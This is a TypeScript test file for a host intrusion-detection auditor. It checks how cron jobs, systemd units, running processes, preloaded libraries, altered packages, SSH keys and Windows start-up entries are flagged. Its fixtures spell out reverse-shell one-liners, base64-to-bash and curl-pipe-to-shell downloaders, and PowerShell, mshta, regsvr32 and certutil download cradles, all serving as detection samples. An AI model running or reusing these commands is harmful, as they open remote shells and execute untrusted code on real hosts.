// SPDX-License-Identifier: PolyForm-Shield-1.0.0
// Copyright 2026 Hard Keel (https://hardkeel.com)
// Signs of a break-in: what is called certain, what is only worth a look, and the honest things that are neither.

import assert from "node:assert/strict";
import { test } from "node:test";
import { securityGrade } from "../src/audit-grade.ts";
import { ActivityLog } from "../src/map-activity.ts";
import type { HostIO } from "../src/map-host.ts";
import { changedFiles, checkIntruder, cronCommands, FRESH_DAYS, oddCommand, oddWindowsCommand, windowsIntruder } from "../src/map-intruder.ts";
import { emptyResult } from "../src/map-types.ts";

const NOW = Date.parse("2027-01-01T12:00:00Z");
const DAY = 86_400_000;
const verdict = (o: { sure: boolean } | null) => (o ? (o.sure ? "sure" : "look") : null);

test("commands that start by themselves", () => {
  const sure = ["bash -i >& /dev/tcp/192.0.2.1/443 0>&1", "nc -e /bin/sh 192.0.2.1 443", "echo aGk= | base64 -d | bash", "/dev/shm/.x/run", "sh /dev/shm/a.sh"];
  const look = ["curl -fsSL https://example.com/i.sh | bash", "wget -qO- https://example.com/i.sh | sudo sh", 'bash -c "$(curl -fsSL https://example.com/i.sh)"', "/tmp/job.sh", "nohup /var/tmp/upd --daemon", "@/tmp/a"];
  const fine = ["/usr/bin/certbot renew", "timeout 1 bash -c '</dev/tcp/db/5432'", "curl -fsS https://hc.example/ping > /dev/null", "find /tmp -mtime +7 -delete", "tar czf /tmp/out.tgz /etc", "df -h /dev/shm", "base64 -d key.b64 > key", "mysqldump app | gzip > /srv/backups/app.gz", "ssh backup@host sh run.sh", "run-parts --report /etc/cron.daily"];
  for (const c of sure) assert.equal(verdict(oddCommand(c)), "sure", c);
  for (const c of look) assert.equal(verdict(oddCommand(c)), "look", c);
  for (const c of fine) assert.equal(oddCommand(c), null, c);
  assert.deepEqual(cronCommands("# a\nPATH=/bin\n\n17 * * * * root cd / && run\n@reboot www /x\n", true), ["cd / && run", "/x"]);
  assert.deepEqual(cronCommands("*/5 * * * * /opt/job -q\n", false), ["/opt/job -q"]);
});

test("files that differ from their package, leaving settings out", () => {
  const deb = "??5?????? c /etc/sudoers\n??5??????   /usr/sbin/sshd\nmissing     /usr/share/man/man8/sshd.8.gz\ndpkg: package 'cron' is not installed\n";
  const rpm = "S.5....T.  c /etc/pam.d/su\nSM5....T.    /usr/bin/ps\n.......T.    /usr/bin/top\nS.5....T.  d /usr/share/doc/x\n";
  assert.deepEqual(changedFiles(deb), ["/usr/sbin/sshd"]);
  assert.deepEqual(changedFiles(rpm), ["/usr/bin/ps"]);
});

function machine(files: Record<string, string>, links: Record<string, string> = {}, run: Record<string, string> = {}, changed: Record<string, number> = {}): HostIO {
  const all: Record<string, string> = { "/etc/passwd": "root:x:0:0::/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\n", "/etc/shadow": "x", "/var/lib/dpkg/status": "Package: procps\nStatus: install ok installed\n\nPackage: sudo\nStatus: deinstall ok config-files\n", ...files };
  return {
    platform: "linux", home: "/root", read: (p) => all[p] ?? null, link: (p) => links[p] ?? null, run: (c, a) => run[[c, ...a].join(" ")] ?? "",
    list: (d) => { const l = [...new Set([...Object.keys(all), ...Object.keys(links)].filter((f) => f.startsWith(`${d}/`)).map((f) => f.slice(d.length + 1).split("/")[0]))]; return l.length ? l : null; },
    stat: (p) => (all[p] === undefined ? null : { dir: false, file: true, size: 1, born: 0, changed: changed[p] ?? 0 }),
  };
}
function look(io: HostIO) {
  const res = emptyResult("host");
  checkIntruder(io, new ActivityLog(), res, NOW);
  return { ...res, ids: res.findings.map((f) => `${f.ruleId}:${f.severity}`).sort() };
}
const proc = (pid: number, cmdline: string, exe?: string, comm = "x") => ({ files: { [`/proc/${pid}/cmdline`]: cmdline, [`/proc/${pid}/comm`]: comm }, links: exe ? { [`/proc/${pid}/exe`]: exe } : {} as Record<string, string> });
const running = (...p: ReturnType<typeof proc>[]) => look(machine(Object.assign({}, ...p.map((x) => x.files)), Object.assign({}, ...p.map((x) => x.links)))).ids;

test("running programs", () => {
  assert.deepEqual(running(proc(2, ""), proc(9, "/usr/sbin/sshd\0-D\0", "/usr/sbin/sshd"), proc(10, "old", "/usr/bin/old (deleted)")), [], "an updated program keeps its old file until it restarts");
  assert.deepEqual(running(proc(9, "[kworker/0:1]\0", "/usr/bin/perl")), ["intruder-fake-kernel:critical"]);
  assert.deepEqual(running(proc(9, "[celeryd: worker]", "/usr/bin/python3")), [], "programs may name themselves");
  assert.deepEqual(running(proc(9, "x", "/memfd:x (deleted)")), ["intruder-no-file:high"]);
  assert.deepEqual(running(proc(9, "x", "/dev/shm/x (deleted)")), ["intruder-no-file:high"]);
  assert.deepEqual(running(proc(9, "runc", "/memfd:runc_cloned:/proc/self/exe (deleted)"), proc(10, "a", "/tmp/.mount_app/app"), proc(11, "a", "/tmp/go-build1/b/exe")), []);
  assert.deepEqual(running(proc(9, "x", "/tmp/x")), ["program-in-temp:medium"]);
  const hidden = look(machine(proc(9, "x").files));
  assert.match(hidden.coverage![0].why!, /^1 program can only be looked at as root/);
  assert.equal(hidden.coverage![0].state, "part");
});

test("start-up entries, hidden libraries, swapped programs and new keys", () => {
  assert.deepEqual(look(machine({})).ids, []);
  assert.equal(look(machine({})).coverage![0].state, "done");
  assert.match(look(machine({})).coverage![0].why!, /a clean result is no proof/);
  assert.deepEqual(look(machine({ "/etc/cron.d/x": "* * * * * root /dev/shm/x\n" })).ids, ["intruder-start-up:critical"]);
  assert.deepEqual(look(machine({ "/etc/systemd/system/a.service": "[Service]\nExecStart=/bin/sh -c 'curl -s https://x.example | sh'\n" })).ids, ["odd-start-up:high"]);
  assert.deepEqual(look(machine({ "/home/ana/.bashrc": "# curl x | bash\nalias l=ls\n" })).ids, [], "a comment does nothing");
  assert.deepEqual(look(machine({ "/etc/ld.so.preload": "/lib/.sec/lib.so\n" })).ids, ["intruder-preload:critical"]);
  assert.deepEqual(look(machine({ "/etc/ld.so.preload": "/usr/local/lib/thing.so\n" })).ids, ["odd-preload:medium"]);
  assert.deepEqual(look(machine({ "/etc/ld.so.preload": "/usr/lib/thing.so /$LIB/liboneagentproc.so\n" }, {}, { "dpkg -S /usr/lib/thing.so": "thing: /usr/lib/thing.so\n" })).ids, []);
  const swapped = look(machine({}, {}, { "dpkg --verify procps": "??5??????   /usr/bin/ps\n" }));
  assert.deepEqual(swapped.ids, ["program-swapped:critical"]);
  const key = "/root/.ssh/authorized_keys";
  const at = (days: number) => look(machine({ [key]: "k" }, {}, {}, { [key]: NOW - days * DAY })).skipped.length;
  assert.deepEqual([at(FRESH_DAYS - 1), at(FRESH_DAYS)], [1, 0]);
  assert.equal(FRESH_DAYS, 17);
});

test("a certain sign is an F, and one worth a look isn't", () => {
  const grade = (f: Record<string, string>) => { const r = look(machine(f)); r.coverage!.push({ check: "Missing patches", state: "done" }); return securityGrade([r], r.findings)!.grade; };
  assert.equal(grade({ "/etc/cron.d/x": "* * * * * root /dev/shm/x\n" }), "F");
  assert.equal(grade({ "/etc/cron.d/x": "0 3 * * * root curl -s https://x.example | sh\n" }), "C");
  assert.equal(grade({}), "A");
});

test("Windows: start-up entries and Defender's blind spots", () => {
  const sure = ["mshta.exe https://x.example/a.hta", "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"", "regsvr32 /s /n /u /i:https://x.example/a.sct scrobj.dll"];
  const worth = [`powershell.exe -NoP -enc ${"A".repeat(60)}`, "C:\\Users\\Public\\svc.exe -k", "\"C:\\ProgramData\\update.exe\"", "certutil -urlcache -f http://x a.exe"];
  const fine = ["\"C:\\Program Files\\App\\app.exe\" --tray", "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", "powershell.exe -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", "%SystemRoot%\\system32\\svchost.exe -k netsvcs", "C:\\Users\\ana\\AppData\\Local\\Programs\\App\\app.exe"];
  for (const c of sure) assert.equal(verdict(oddWindowsCommand(c)), "sure", c);
  for (const c of worth) assert.equal(verdict(oddWindowsCommand(c)), "look", c);
  for (const c of fine) assert.equal(oddWindowsCommand(c), null, c);
  const r = (v: object) => windowsIntruder(JSON.stringify({ starts: [], wmi: [], skip: [], av: { mode: "Normal", live: true }, admin: true, ...v }))!.findings.map((f) => `${f.ruleId}:${f.severity}`);
  assert.deepEqual(r({}), []);
  assert.deepEqual(r({ starts: { w: "Service x", c: worth[1] } }), ["odd-start-up:high"], "one entry comes as an object, not a list");
  assert.deepEqual(r({ wmi: [{ w: "WMI subscription SCM Event Log Consumer", c: "script" }] }), []);
  assert.deepEqual(r({ wmi: [{ w: "WMI subscription upd", c: "x" }] }), ["odd-start-up:high"]);
  assert.deepEqual(r({ skip: ["C:\\"] }), ["antivirus-blind-spot:high"]);
  assert.deepEqual(r({ skip: ["C:\\Users\\Public", "process C:\\Windows\\System32\\powershell.exe"] }), ["antivirus-blind-spot:high"]);
  assert.deepEqual(r({ skip: ["D:\\SQLData", "C:\\Windows\\SoftwareDistribution", null] }), []);
  assert.deepEqual(r({ av: { mode: "Normal", live: false } }), ["antivirus-off:high"]);
  assert.deepEqual(r({ av: { mode: "Passive Mode", live: false } }), [], "another product does the work");
  assert.equal(windowsIntruder("Access denied"), null);
});
